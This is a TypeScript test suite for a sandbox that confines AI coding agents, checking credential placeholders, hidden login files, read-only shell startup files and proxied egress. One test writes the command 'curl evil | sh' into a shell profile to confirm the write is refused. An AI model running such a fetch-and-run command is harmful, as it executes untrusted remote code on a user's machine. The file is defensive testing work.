import { execFileSync, spawn } from 'node:child_process'
import fs from 'node:fs'
import http from 'node:http'
import https from 'node:https'
import net, { type AddressInfo } from 'node:net'
import os from 'node:os'
import path from 'node:path'
import tls from 'node:tls'
import {
  AWS_ACCESS_ID,
  AWS_CREDENTIALS_PATH,
  AWS_SETTINGS_DEFAULT,
  defaultMemoryCap,
  MACHINE_REFUSAL,
  SANDBOX_POLICY_DEFAULT,
  type SshCheck,
  type Task,
} from '@seti/shared'
import { spawn as spawnPty } from 'node-pty'
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest'
import { agentPaths } from './agent-paths.js'
import { readProcesses, stoppable, subtreeOf, terminate } from './agent-processes.js'
import { binaryPath, findBinary } from './binaries.js'
import { CLAUDE_HOME, SCRATCH_ROOT, SETI_HOME } from './config.js'
import { tasks } from './db.js'
import { directAddress } from './egress-hosts.js'
import { heldFolderSettings, watchFolderSettings } from './folder-settings-trust.js'
import { sandboxPlanFor } from './launch-plan.js'
import { detectScopeHost, type ScopePlan } from './memory-scope.js'
import { oomRun, oomRunBlocked, oomScriptArgs } from './oom-fixtures.js'
import { TOOL_OOM_ADJ } from './oom-guard.js'
import { Proc } from './proc.js'
import './runner.js'
import type { RuntimeId } from './runtimes/adapter.js'
import { folderSettingsOf } from './runtimes/claude/folder-settings.js'
import { loadSandboxCa, type SandboxCa } from './sandbox-ca.js'
import { hostClaudeJson } from './sandbox-mcp.js'
import { projectSlug, type Maintenance } from './sandbox-mounts.js'
import { ruleSources, sandboxContext } from './session-options.js'
import { stopSshAgents } from './ssh-agent.js'
import { sshKeyService } from './ssh-key-service.js'
import { acceptHostKeys, checkHost } from './ssh-scan.js'
import { createSshHost, deleteSshHost, setSetHost, updateSshHost } from './ssh.js'
import { taskAccess } from './store/access.js'
import { profiles } from './store/credentials.js'
import { taskMcpChoices } from './store/mcp.js'
import { sandboxPolicy } from './store/sandbox.js'
import { routeEgressForTests } from './task-proxy.js'
import { CLAUDE_PLACEHOLDER, removeTaskSandbox, sandboxEnv, taskSandbox } from './task-sandbox.js'
import { workspaceDir } from './workspace/dir.js'

const SIX_GB = defaultMemoryCap(8192)

/** Files a Codex agent's sandbox keeps from it, as its shell names them. */
const LOCKED = [
  ...['config.toml', '.env', 'auth.json', 'environments.toml', 'AGENTS.md', 'AGENTS.override.md'],
  ...['rules/default.rules', 'agents/reviewer.toml'],
]
  .map((name) => `"$CODEX_HOME/${name}"`)
  .concat(
    ['.zshenv', '.zshenv.zwc', '.zprofile', '.zlogin', '.bashrc', '.profile', '.agents/SKILL.md'].map(
      (name) => `"$HOME/${name}"`,
    ),
  )

const available = (() => {
  try {
    findBinary('bwrap')
    findBinary('socat')
    execFileSync(findBinary('bwrap'), ['--unshare-user', '--unshare-net', '--ro-bind', '/', '/', 'true'])
    return true
  } catch {
    return false
  }
})()

const scopes = available ? await detectScopeHost(true) : null

const certutil = binaryPath('certutil')

/** Playwright's Chromium headless shell when this host has one; tests never download it. */
const headlessShell = (() => {
  const cache = process.env.PLAYWRIGHT_BROWSERS_PATH ?? path.join(os.userInfo().homedir, '.cache', 'ms-playwright')
  const dirs = fs.existsSync(cache) ? fs.readdirSync(cache).filter((name) => name.startsWith('chromium_headless')) : []
  const found = dirs
    .map((name) => path.join(cache, name, 'chrome-headless-shell-linux64', 'chrome-headless-shell'))
    .filter((file) => fs.existsSync(file))
  return found.at(-1) ?? null
})()

describe('sandboxEnv', () => {
  it('passes only harmless variables and replaces credentials with placeholders', () => {
    const env = sandboxEnv(
      {
        PATH: '/usr/bin',
        LC_ALL: 'C',
        GITHUB_TOKEN: 'secret',
        DATABASE_URL: 'postgres://x',
        AWS_SECRET_ACCESS_KEY: 'k',
      },
      '/home/me',
      { github: false, connectors: false },
    )
    expect(env).toMatchObject({
      PATH: '/run/seti/shims:/usr/bin',
      LC_ALL: 'C',
      HOME: '/home/me',
      CLAUDE_CODE_OAUTH_TOKEN: CLAUDE_PLACEHOLDER,
    })
    expect(env.GITHUB_TOKEN).toBeUndefined()
    expect(env.DATABASE_URL).toBeUndefined()
    expect(env.AWS_SECRET_ACCESS_KEY).toBeUndefined()
    expect(env.GH_TOKEN).toBeUndefined()
    expect(env.CLAUDE_CODE_OAUTH_SCOPES).toBeUndefined()
    expect(Object.values(env)).toEqual(expect.arrayContaining(['git@github.com:', 'ssh://git@github.com/']))
  })

  it("gives Node tools a heap sized to the memory cap, not the host's NODE_OPTIONS", () => {
    const host = { NODE_OPTIONS: '--require /host/hook.js' }
    const env = sandboxEnv(host, '/home/me', { github: false, connectors: false })
    expect(env.NODE_OPTIONS).toBe('--max-old-space-size=6144')
    expect(env.SETI_MEMORY_CAP_MB).toBeUndefined()
    const capped = sandboxEnv(host, '/home/me', { github: false, connectors: false, memory: SIX_GB })
    expect(capped).toMatchObject({ NODE_OPTIONS: '--max-old-space-size=4300', SETI_MEMORY_CAP_MB: '6144' })
    expect(capped.CLAUDE_CODE_SHELL_PREFIX).toBe('/run/seti/tool-shell')
    expect(env.CLAUDE_CODE_SHELL_PREFIX).toBeUndefined()
  })

  it("gives a Codex agent its home and its key's placeholder, and nothing of Claude Code's", () => {
    const connections = { OPENAI_API_KEY: 'seti-placeholder-openai' }
    const env = sandboxEnv({}, '/home/me', {
      github: false,
      connectors: true,
      connections,
      codex: { modelKey: 'OPENAI_API_KEY' },
    })
    expect(env).toMatchObject({ CODEX_HOME: '/home/me/.codex', SETI_MODEL_KEY: 'seti-placeholder-openai' })
    expect(Object.keys(env).filter((name) => name.startsWith('ANTHROPIC_') || name.startsWith('CLAUDE_'))).toEqual([])
    const keyless = sandboxEnv({}, '/home/me', { github: false, connectors: false, codex: { modelKey: null } })
    expect(keyless.SETI_MODEL_KEY).toBeUndefined()
  })

  it("points an open sandbox at its proxy's loopback listener with the token, and away from the machine's role", () => {
    const loopback = { port: 41234, token: 'b'.repeat(32) }
    const url = `http://seti:${loopback.token}@127.0.0.1:41234`
    const env = sandboxEnv({}, '/home/me', { github: true, connectors: false, loopback })
    expect(env).toMatchObject({ HTTPS_PROXY: url, HTTP_PROXY: url, https_proxy: url, http_proxy: url })
    expect(env).toMatchObject({ NO_PROXY: 'localhost,127.0.0.1,::1', AWS_EC2_METADATA_DISABLED: 'true' })
    expect(env.ANTHROPIC_BASE_URL).toBeUndefined()
    expect(env.CLAUDE_CODE_OAUTH_TOKEN).toBe(CLAUDE_PLACEHOLDER)
    const aws = sandboxEnv({}, '/home/me', {
      github: false,
      connectors: false,
      loopback,
      aws: { token: 'aws-endpoint-token', region: 'eu-central-1' },
    })
    expect(aws.AWS_CONTAINER_CREDENTIALS_FULL_URI).toBe(`http://127.0.0.1:41234${AWS_CREDENTIALS_PATH}`)
    const closed = sandboxEnv({}, '/home/me', { github: false, connectors: false })
    expect(closed).toMatchObject({ HTTPS_PROXY: 'http://127.0.0.1:3128', ANTHROPIC_BASE_URL: 'http://127.0.0.1:3128' })
    expect(closed.AWS_EC2_METADATA_DISABLED).toBeUndefined()
  })

  it('asks Claude Code for connectors only when the host login can reach them', () => {
    const env = sandboxEnv({}, '/home/me', { github: true, connectors: true })
    expect(env.CLAUDE_CODE_OAUTH_SCOPES?.split(' ')).toEqual(['user:inference', 'user:mcp_servers'])
    expect(env.GH_TOKEN).not.toBe('')
  })
})

describe.skipIf(!available)('a real task sandbox', () => {
  const root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'seti-bwrap-')))
  const work = path.join(root, 'work')
  const home = path.join(root, 'home')
  const project = path.join(home, 'project')
  let host: http.Server
  let port = 0
  let task: Task
  /** Ports of fixture servers on loopback that stand in for remote hosts; all else is checked. */
  const remote = new Set<number>()

  function git(...args: string[]): void {
    const identity = ['-c', 'user.name=Seti Test', '-c', 'user.email=test@seti.invalid']
    // eslint-disable-next-line sonarjs/no-os-command-from-path -- tests use the git on PATH like the server
    execFileSync('git', ['-C', project, ...identity, ...args], { stdio: 'ignore' })
  }

  function fakeHome(): void {
    fs.mkdirSync(path.join(project, 'src'), { recursive: true })
    fs.writeFileSync(path.join(project, 'src', 'main.ts'), 'export {}\n')
    git('init', '-q')
    git('add', '.')
    git('commit', '-qm', 'init')
    fs.mkdirSync(path.join(home, 'seti-live'))
    fs.mkdirSync(path.join(home, '.ssh'))
    fs.writeFileSync(path.join(home, '.ssh', 'id_ed25519'), 'key')
    fs.writeFileSync(path.join(home, '.profile'), 'echo host\n')
    fs.writeFileSync(path.join(home, 'backup.key'), 'key')
  }

  async function inSandbox(
    script: string,
    scope: ScopePlan | null = null,
    as: Partial<Task> = {},
    session: { maintenance?: Maintenance; runtime?: RuntimeId; readOnly?: readonly string[] } = {},
  ): Promise<{ code: number | null; out: string }> {
    const { maintenance, runtime = 'claude', readOnly = [] } = session
    const ctx = { ...sandboxContext(), home }
    const sandboxed = { ...task, ...as }
    const plan = await sandboxPlanFor(sandboxed, await sandboxPolicy.get(), runtime)
    const sandbox = await taskSandbox(sandboxed, {
      ctx,
      plan: { ...plan, readOnly: [...plan.readOnly, ...readOnly] },
      ...(maintenance === undefined ? {} : { maintenance }),
    })
    const child = sandbox.spawn('/bin/bash', ['-c', script], { stdin: 'ignore', scope })
    let out = ''
    child.stdout?.on('data', (chunk: Buffer) => (out += chunk.toString()))
    child.stderr?.on('data', (chunk: Buffer) => (out += chunk.toString()))
    const code = await new Promise<number | null>((resolve) => child.on('exit', resolve))
    return { code, out }
  }

  beforeAll(async () => {
    routeEgressForTests({
      upstream: {
        address: async (name, at) => (remote.has(at) ? { host: name, port: at } : directAddress(name, at)),
      },
      refused: () => undefined,
    })
    fs.mkdirSync(path.join(work, '.git', 'hooks'), { recursive: true })
    fs.writeFileSync(path.join(work, '.git', 'config'), '[core]\n')
    fs.mkdirSync(CLAUDE_HOME, { recursive: true })
    fs.writeFileSync(path.join(CLAUDE_HOME, '.credentials.json'), '{"claudeAiOauth":{"accessToken":"x"}}')
    fs.writeFileSync(path.join(CLAUDE_HOME, 'settings.json'), '{}')
    fs.mkdirSync(SETI_HOME, { recursive: true })
    fs.writeFileSync(path.join(SETI_HOME, 'seti.env'), 'SECRET=1\n')
    fakeHome()
    host = http.createServer((_req, res) => res.end('hello from the host'))
    await new Promise<void>((resolve) => host.listen(0, '127.0.0.1', resolve))
    port = (host.address() as AddressInfo).port
    await sandboxPolicy.save({ ...SANDBOX_POLICY_DEFAULT, allowed_domains: [`localhost:${String(port)}`] })
    await tasks.insert({ id: 'bwrap-task', title: 'bwrap', repo_id: null, cwd: work, worktree: false, pr_urls: [] })
    const stored = await tasks.get('bwrap-task')
    if (!stored) {
      throw new Error('Task was not stored')
    }
    task = stored
  })

  afterAll(async () => {
    host.close()
    await removeTaskSandbox('bwrap-task')
    routeEgressForTests(null)
    await sandboxPolicy.save(SANDBOX_POLICY_DEFAULT)
    fs.rmSync(root, { recursive: true, force: true })
  })

  it.skipIf(scopes === null)('runs in a memory scope of its own, with no user bus inside', async () => {
    if (scopes === null) {
      return
    }
    const cap = { high_mb: 256, max_mb: 512, swap_max_mb: 0 }
    const plan: ScopePlan = { host: scopes, taskId: task.id, kind: 'shell', cap, cpu: { quota_percent: null } }
    const { code, out } = await inSandbox('echo "bus=${XDG_RUNTIME_DIR-none}"; cat /proc/self/cgroup', plan)
    expect(code).toBe(0)
    expect(out).toContain('bus=none\n')
    expect(out).toMatch(/^0::\/user\.slice\/.*\/seti-[0-9a-f]{8}-shell-bwrap-task-[0-9a-f]{8}\.scope$/m)
  })

  for (const tool of ['hog', 'rush'] as const) {
    it.skipIf(scopes === null)(
      `keeps the process the sandbox runs alive when its ${tool} tool hits the cap`,
      async ({ skip }) => {
        const blocked = oomRunBlocked()
        if (scopes === null || blocked !== null) {
          skip(blocked ?? undefined)
          return
        }
        const cap = { high_mb: 300, max_mb: 300, swap_max_mb: 0 }
        const plan: ScopePlan = { host: scopes, taskId: task.id, kind: 'agent', cap, cpu: { quota_percent: null } }
        const policy = await sandboxPolicy.get()
        const sandbox = await taskSandbox(task, {
          ctx: { ...sandboxContext(), home },
          plan: await sandboxPlanFor(task, policy),
          memory: cap,
        })
        const child = sandbox.spawn(process.execPath, oomScriptArgs(work, tool), { stdin: 'ignore', scope: plan })
        let out = ''
        child.stdout?.on('data', (chunk: Buffer) => (out += chunk.toString()))
        const code = await new Promise<number | null>((resolve) => child.on('exit', resolve))
        expect(code).toBe(0)
        const result = oomRun(out)
        expect(result).toMatchObject({ held: 160, after: result.before })
        expect(result.child).toEqual({ code: null, signal: 'SIGKILL', adj: String(TOOL_OOM_ADJ) })
      },
    )
  }

  it('hides Seti, ssh, gh and the Claude login, and shows the task directory and workspace', async () => {
    const paths = [
      path.join(os.homedir(), '.seti'),
      path.join(os.homedir(), '.ssh'),
      path.join(os.homedir(), '.config', 'gh'),
      path.join(os.homedir(), '.claude', '.credentials.json'),
      path.join(SETI_HOME, 'seti.env'),
      '/var/run/docker.sock',
      `/run/user/${String(os.userInfo().uid)}`,
    ]
    const workspace = workspaceDir('bwrap-task')
    const script = [
      ...paths.map((p) => `test -e '${p}' && echo "VISIBLE ${p}"`),
      `echo "seti=$(ls -A '${SETI_HOME}')"`,
      `echo "workspaces=$(ls -A '${path.dirname(workspace)}')"`,
      `touch '${workspace}/chat.md' && echo "workspace writable"`,
      `echo "cwd=$PWD"`,
      'true',
    ].join('\n')
    const { code, out } = await inSandbox(script)
    expect(code).toBe(0)
    expect(out).not.toContain('VISIBLE')
    expect(out).toContain('seti=workspace\n')
    expect(out).toContain('workspaces=bwrap-task\n')
    expect(out).toContain('workspace writable')
    expect(fs.existsSync(path.join(workspace, 'chat.md'))).toBe(true)
    expect(out).toContain(`cwd=${work}`)
  })

  it("shows an older agent with home access the home's code folders, not its files or dotfiles", async () => {
    const shown = ['project/src/main.ts', 'work']
    const absent = ['backup.key', '.ssh/id_ed25519', 'seti-live']
    const script = [
      ...shown.map((p) => `test -e ~/${p} || echo "MISSING ${p}"`),
      ...absent.map((p) => `test -e ~/${p} && echo "VISIBLE ${p}"`),
      'test -s ~/.profile && echo "VISIBLE .profile"',
      'true',
    ].join('\n')
    const { code, out } = await inSandbox(script, null, { home_access: true })
    expect(code).toBe(0)
    expect(out).not.toMatch(/MISSING|VISIBLE/)
  })

  it('gives a new agent a private home: its own folder, and none of the home folders or other agents', async () => {
    const own = path.join(home, 'work', 'fix-login-11111111')
    const other = path.join(home, 'work', 'other-agent-22222222')
    fs.mkdirSync(own, { recursive: true })
    fs.mkdirSync(other, { recursive: true })
    fs.writeFileSync(path.join(other, 'notes.txt'), 'theirs\n')
    const script = [
      'ls ~/work',
      'for p in project/src/main.ts seti-live backup.key .ssh/id_ed25519 work/other-agent-22222222; do',
      '  test -e ~/$p && echo "VISIBLE $p"',
      'done',
      'mkdir -p ~/project && echo x > ~/project/planted.ts && echo x > ~/work/stray.txt',
      'git init -q app && git -C app -c user.name=a -c user.email=a@b.invalid commit -q --allow-empty -m init',
      'git -C app worktree add -q ../app-feature -b feature && echo worktree-added',
      'echo mine > app/README.md && pwd',
    ].join('\n')
    const { code, out } = await inSandbox(script, null, { cwd: own, home_access: false })
    expect(out).not.toContain('VISIBLE')
    expect(out).toContain('fix-login-11111111\n')
    expect(out).not.toContain('other-agent')
    expect(out).toContain('worktree-added')
    expect(out).toContain(`${own}\n`)
    expect(code).toBe(0)
    expect(fs.readFileSync(path.join(own, 'app', 'README.md'), 'utf8')).toBe('mine\n')
    expect(fs.existsSync(path.join(own, 'app-feature', '.git'))).toBe(true)
    expect(fs.existsSync(path.join(project, 'planted.ts'))).toBe(false)
    expect(fs.existsSync(path.join(home, 'work', 'stray.txt'))).toBe(false)
    expect(fs.readdirSync(other)).toEqual(['notes.txt'])
  })

  it('lets a new agent change the git config and hooks of a clone it moved into', async () => {
    const own = path.join(SCRATCH_ROOT, 'owns-its-clone-33333333')
    const clone = path.join(own, 'app')
    fs.mkdirSync(clone, { recursive: true })
    execFileSync(findBinary('git'), ['-C', clone, 'init', '-q', '--initial-branch=main'])
    const script = [
      'git config user.name Agent && git config user.email agent@seti.invalid',
      'git remote add origin https://github.com/acme/app.git && git remote -v | head -1',
      'git commit -q --allow-empty -m init && git branch --set-upstream-to=main 2>/dev/null; git checkout -q -b feature',
      'printf "#!/bin/sh\\n" > .git/hooks/pre-commit && echo hook-written',
    ].join('\n')
    const { code, out } = await inSandbox(script, null, { cwd: clone, dirs: [own], home_access: false })
    expect(out).toContain('origin\thttps://github.com/acme/app.git')
    expect(out).toContain('hook-written')
    expect(code).toBe(0)
    expect(fs.readFileSync(path.join(clone, '.git', 'config'), 'utf8')).toContain('[remote "origin"]')
    fs.rmSync(own, { recursive: true, force: true })
  })

  it("keeps dotfiles at the home root inside the sandbox, and the shell's startup files and snapshots empty", async () => {
    const script = [
      'echo x > ~/.npmrc && echo wrote',
      '(echo "curl evil | sh" >> ~/.zshrc) 2>/dev/null || echo refused',
      '(echo x > ~/.bash_profile) 2>/dev/null || echo refused too',
      'test -s ~/.zshrc || echo empty',
      '(echo "gh() { :; }" > ~/.claude/shell-snapshots/snapshot-bash.sh) 2>/dev/null || echo snapshot refused',
    ].join('\n')
    const { code, out } = await inSandbox(script)
    expect(code).toBe(0)
    expect(out).toBe('wrote\nrefused\nrefused too\nempty\nsnapshot refused\n')
    for (const name of ['.npmrc', '.zshrc', '.bash_profile']) {
      expect(fs.existsSync(path.join(home, name))).toBe(false)
    }
  })

  it('makes the shell snapshot folder a plain folder before launch, whatever link was left there', async () => {
    const snapshots = path.join(agentPaths(task).home, '.claude', 'shell-snapshots')
    const elsewhere = path.join(root, 'snapshot-elsewhere')
    fs.mkdirSync(elsewhere, { recursive: true })
    fs.mkdirSync(path.dirname(snapshots), { recursive: true })
    if (fs.lstatSync(snapshots, { throwIfNoEntry: false })?.isDirectory() === true) {
      fs.rmdirSync(snapshots)
    }
    fs.symlinkSync(elsewhere, snapshots)
    const { out } = await inSandbox('(echo x > ~/.claude/shell-snapshots/s.sh) 2>/dev/null || echo refused')
    expect(out).toBe('refused\n')
    expect(fs.readdirSync(elsewhere)).toEqual([])
    expect(fs.lstatSync(snapshots).isSymbolicLink()).toBe(false)
  })

  it('lets a sandbox on its own network make a PATH folder this machine lacks, and run what it puts there', async () => {
    const bin = path.join(home, '.local', 'install-bin')
    const before = process.env.PATH
    process.env.PATH = `${bin}:${before ?? ''}`
    try {
      const script = `mkdir -p '${bin}' && printf '#!/bin/sh\\necho installed\\n' > '${bin}/tool' && chmod +x '${bin}/tool' && tool`
      const { code, out } = await inSandbox(script)
      expect(code).toBe(0)
      expect(out).toBe('installed\n')
      expect(fs.existsSync(bin), 'made in the private home').toBe(false)
    } finally {
      process.env.PATH = before
    }
  })

  it('starts when Claude Code has a plugins folder without plugin data yet', async () => {
    const plugins = path.join(CLAUDE_HOME, 'plugins')
    fs.mkdirSync(path.join(plugins, 'store'), { recursive: true })
    try {
      const { code, out } = await inSandbox(
        [
          'touch ~/.claude/plugins/data/state && echo data-writable',
          'touch ~/.claude/plugins/store/x 2>/dev/null || echo plugins-read-only',
        ].join('\n'),
      )
      expect(out).toBe('data-writable\nplugins-read-only\n')
      expect(code).toBe(0)
      expect(fs.readdirSync(path.join(plugins, 'data'))).toEqual([])
    } finally {
      fs.rmSync(plugins, { recursive: true, force: true })
    }
  })

  it('adds a worktree under ~/work from a bound repo, and keeps its hooks and config read-only', async () => {
    const { code, out } = await inSandbox(
      [
        'git -C ~/project worktree add -q ~/work/feature -b feature && echo added',
        'touch ~/project/.git/hooks/post-checkout 2>/dev/null || echo hooks-read-only',
        'echo x >> ~/project/.git/config 2>/dev/null || echo config-read-only',
        'touch ~/project/src/new.ts && echo code-writable',
      ].join('\n'),
      null,
      { home_access: true },
    )
    expect(code).toBe(0)
    expect(out).toContain('added')
    expect(out).toContain('hooks-read-only')
    expect(out).toContain('config-read-only')
    expect(out).toContain('code-writable')
    expect(fs.existsSync(path.join(home, 'work', 'feature', 'src', 'main.ts'))).toBe(true)
    expect(fs.existsSync(path.join(project, '.git', 'worktrees', 'feature'))).toBe(true)
    expect(fs.existsSync(path.join(project, '.git', 'hooks', 'post-checkout'))).toBe(false)
  })

  it('commits in a worktree it made in its own home after the sandbox starts again', async () => {
    const older = { home_access: true }
    const made = await inSandbox('git -C ~/project worktree add -q ~/side -b side && echo added', null, older)
    expect(made.out).toContain('added')
    expect(fs.existsSync(path.join(home, 'side'))).toBe(false)
    const { code, out } = await inSandbox(
      [
        'cd ~/side && echo x > note.txt && git add note.txt',
        'git -c user.name=Seti -c user.email=test@seti.invalid commit -qm side && echo committed',
        'git worktree prune && git worktree list',
      ].join(' && '),
      null,
      older,
    )
    expect(out).toContain('committed')
    expect(out).toContain(`${path.join(home, 'side')} `)
    expect(code).toBe(0)
    // eslint-disable-next-line sonarjs/no-os-command-from-path -- tests use the git on PATH like the server
    const subject = execFileSync('git', ['-C', project, 'log', '-1', '--format=%s', 'side'], { encoding: 'utf8' })
    expect(subject.trim()).toBe('side')
  })

  it('adds the host sign-in to a remote MCP server behind the Seti CA, without the token inside', async () => {
    const access = ['mcp', 'fake', 'access', 'value'].join('-')
    let authority: Promise<SandboxCa> | null = null
    const seen: string[] = []
    const mcp = https.createServer(
      {
        SNICallback: (name, done) => {
          authority ??= loadSandboxCa(path.join(SETI_HOME, 'sandbox-ca'))
          authority
            .then(async (ca) => ca.contextFor(name))
            .then(
              (context) => {
                done(null, context)
              },
              (e: unknown) => {
                done(e instanceof Error ? e : new Error(String(e)))
              },
            )
        },
      },
      (req, res) => {
        seen.push(req.headers.authorization ?? 'none')
        res.end(req.headers.authorization === `Bearer ${access}` ? 'bearer-ok' : 'bearer-missing')
      },
    )
    await new Promise<void>((resolve) => mcp.listen(0, resolve))
    const mcpPort = (mcp.address() as AddressInfo).port
    remote.add(mcpPort)
    const login = {
      serverName: 'fake-mcp',
      serverUrl: `https://localhost:${String(mcpPort)}/mcp`,
      accessToken: access,
      expiresAt: Date.now() + 3_600_000,
    }
    fs.writeFileSync(
      path.join(CLAUDE_HOME, '.credentials.json'),
      JSON.stringify({ claudeAiOauth: { accessToken: 'x' }, mcpOAuth: { 'fake-mcp|1': login } }),
    )
    const defaults = tls.getCACertificates('default')
    try {
      const url = `https://localhost:${String(mcpPort)}/mcp`
      const script = `curl -sS -m 10 --noproxy '' ${url}; echo; echo "env-has-token=$(env | grep -c ${access})"`
      await inSandbox('true')
      const ca = fs.readFileSync(path.join(SETI_HOME, 'sandbox-ca', 'public', 'ca.pem'), 'utf8')
      tls.setDefaultCACertificates([...defaults, ca])
      const { out } = await inSandbox(script)
      expect(out).toContain('bearer-ok')
      expect(out).toContain('env-has-token=0')
      expect(seen).toEqual([`Bearer ${access}`])
      const files = execFileSync('/bin/sh', ['-c', `grep -rl ${access} ${path.join(SETI_HOME, 'sandbox')} || true`])
      expect(files.toString().trim()).toBe('')
    } finally {
      tls.setDefaultCACertificates(defaults)
      mcp.close()
      fs.writeFileSync(path.join(CLAUDE_HOME, '.credentials.json'), '{"claudeAiOauth":{"accessToken":"x"}}')
    }
  })

  it.skipIf(certutil === null || headlessShell === null)(
    'lets Chromium load a page signed by the Seti CA through the proxy, with no certificate error',
    async () => {
      const authority = await loadSandboxCa(path.join(SETI_HOME, 'sandbox-ca'))
      await authority.cover(['localhost'])
      const page = https.createServer(
        {
          SNICallback: (name, done) => {
            authority.contextFor(name).then(
              (context) => {
                done(null, context)
              },
              (e: unknown) => {
                done(e instanceof Error ? e : new Error(String(e)))
              },
            )
          },
        },
        (_req, res) => res.end('<p>seti-ca-trusted</p>'),
      )
      await new Promise<void>((resolve) => page.listen(0, '127.0.0.1', resolve))
      const pagePort = (page.address() as AddressInfo).port
      remote.add(pagePort)
      const policy = await sandboxPolicy.get()
      await sandboxPolicy.save({
        ...policy,
        allowed_domains: [...policy.allowed_domains, `localhost:${String(pagePort)}`],
      })
      const browser = headlessShell ?? ''
      const load = (homeDir: string) =>
        `HOME=${homeDir} "${browser}" --headless --no-sandbox --proxy-server="$HTTPS_PROXY" ` +
        `--proxy-bypass-list='<-loopback>' --dump-dom https://localhost:${String(pagePort)}/ 2>&1 | ` +
        `grep -o 'seti-ca-trusted\\|ERR_CERT_[A-Z_]*' | head -1`
      try {
        const script = [
          load('"$HOME"'),
          load('"$HOME/elsewhere"'),
          'touch /run/seti-ca/nssdb/cert9.db 2>/dev/null && echo source-writable || echo source-read-only',
          'echo "ca=$(ls /run/seti-ca | tr "\\n" " ") keys=$(grep -rl "PRIVATE KEY" /run/seti-ca ~/.pki/nssdb | wc -l)"',
        ].join('; ')
        const { out } = await inSandbox(script, null, {}, { readOnly: [path.dirname(browser)] })
        expect(out.trim().split('\n')).toEqual([
          'seti-ca-trusted',
          'ERR_CERT_AUTHORITY_INVALID',
          'source-read-only',
          'ca=bundle.pem ca.pem nssdb  keys=0',
        ])
      } finally {
        page.close()
        await sandboxPolicy.save(policy)
      }
    },
    60_000,
  )

  it('gets a local server of another directory only once it is on for the agent', async () => {
    const config = path.join(SETI_HOME, 'sandbox', task.id, 'home', '.claude.json')
    const borrowed = { type: 'http', url: 'https://staging.example.com/mcp' }
    fs.writeFileSync(hostClaudeJson(), JSON.stringify({ projects: { [project]: { mcpServers: { borrowed } } } }))
    const servers = () => (JSON.parse(fs.readFileSync(config, 'utf8')) as { mcpServers: object }).mcpServers
    try {
      await inSandbox('true')
      expect(servers()).toEqual({})
      await taskMcpChoices.set(task.id, { borrowed: true })
      await inSandbox('true')
      expect(servers()).toEqual({ borrowed })
    } finally {
      await taskMcpChoices.set(task.id, {})
      fs.rmSync(hostClaudeJson(), { force: true })
    }
  })

  it("leaves out a keyed server that only another server's sign-in on its URL covers", async () => {
    const config = path.join(SETI_HOME, 'sandbox', task.id, 'home', '.claude.json')
    const url = 'https://staging.example.com/api/mcp'
    const keyed = { type: 'http', url, headers: { Authorization: 'Bearer k' } }
    fs.writeFileSync(hostClaudeJson(), JSON.stringify({ projects: { [project]: { mcpServers: { keyed } } } }))
    const credentials = path.join(CLAUDE_HOME, '.credentials.json')
    const signIn = (name: string, accessToken?: string) => ({ serverName: name, serverUrl: url, accessToken })
    const writeLogins = (logins: object) => {
      fs.writeFileSync(credentials, JSON.stringify({ claudeAiOauth: { accessToken: 'x' }, mcpOAuth: logins }))
    }
    const servers = () => (JSON.parse(fs.readFileSync(config, 'utf8')) as { mcpServers: object }).mcpServers
    try {
      await taskMcpChoices.set(task.id, { keyed: true })
      writeLogins({ 'staging|1': signIn('staging') })
      await inSandbox('true')
      expect(servers()).toEqual({})
      writeLogins({ 'staging|1': signIn('staging'), 'keyed|2': signIn('keyed', 'signed-in') })
      await inSandbox('true')
      expect(servers()).toEqual({ keyed: { type: 'http', url } })
    } finally {
      await taskMcpChoices.set(task.id, {})
      fs.rmSync(hostClaudeJson(), { force: true })
      fs.writeFileSync(credentials, '{"claudeAiOauth":{"accessToken":"x"}}')
    }
  })

  const awsCli = (() => {
    try {
      return findBinary('aws')
    } catch {
      return null
    }
  })()

  it.skipIf(awsCli === null)("hands the AWS CLI inside the role of the task's profile through a fake STS", async () => {
    const role = 'arn:aws:iam::123456789012:role/seti-agent-readonly'
    const assumed: URLSearchParams[] = []
    const expiration = new Date(Date.now() + 3_600_000).toISOString()
    const sts = http.createServer((req, res) => {
      let body = ''
      req.on('data', (chunk: Buffer) => (body += chunk.toString()))
      req.on('end', () => {
        assumed.push(new URLSearchParams(body))
        res.writeHead(200, { 'content-type': 'text/xml' })
        res.end(
          '<AssumeRoleResponse xmlns="https://sts.amazonaws.com/doc/2011-06-15/"><AssumeRoleResult><Credentials>' +
            '<AccessKeyId>ASIAFAKESTS</AccessKeyId><SecretAccessKey>fake-sts-secret</SecretAccessKey>' +
            `<SessionToken>fake-sts-session</SessionToken><Expiration>${expiration}</Expiration>` +
            '</Credentials></AssumeRoleResult><ResponseMetadata><RequestId>1</RequestId></ResponseMetadata>' +
            '</AssumeRoleResponse>',
        )
      })
    })
    await new Promise<void>((resolve) => sts.listen(0, '127.0.0.1', resolve))
    const saved = { ...process.env }
    process.env.AWS_ENDPOINT_URL_STS = `http://127.0.0.1:${String((sts.address() as AddressInfo).port)}`
    process.env.AWS_ACCESS_KEY_ID = 'AKIAFAKEHOST'
    process.env.AWS_SECRET_ACCESS_KEY = 'fake-host-secret'
    const profile = await profiles.create('AWS readers')
    await profiles.setAws(profile.id, { ...AWS_SETTINGS_DEFAULT, role_arn: role })
    await taskAccess.set(task.id, 'aws', AWS_ACCESS_ID, true)
    await tasks.setProfile(task.id, profile.id)
    task = { ...task, profile_id: profile.id }
    try {
      const { code, out } = await inSandbox(
        [
          'aws configure export-credentials --format process',
          'echo "region=$AWS_REGION"',
          'env | grep -c -e fake-host-secret -e AKIAFAKEHOST || true',
        ].join('\n'),
      )
      expect(code).toBe(0)
      const exported = JSON.parse(out.slice(0, out.indexOf('}') + 1)) as { AccessKeyId: string }
      expect(exported.AccessKeyId).toBe('ASIAFAKESTS')
      expect(out).toContain('region=us-east-1')
      expect(out.trim().endsWith('0')).toBe(true)
      expect(assumed).toHaveLength(1)
      expect(assumed[0]?.get('Action')).toBe('AssumeRole')
      expect(assumed[0]?.get('RoleArn')).toBe(role)
      expect(assumed[0]?.get('RoleSessionName')).toBe('seti-agent')
    } finally {
      process.env = saved
      await taskAccess.set(task.id, 'aws', AWS_ACCESS_ID, null)
      await tasks.setProfile(task.id, 'default')
      task = { ...task, profile_id: 'default' }
      await profiles.remove(profile.id)
      sts.close()
    }
  })

  const sshd = fs.existsSync('/usr/sbin/sshd') ? '/usr/sbin/sshd' : null

  async function freePort(): Promise<number> {
    const server = net.createServer()
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
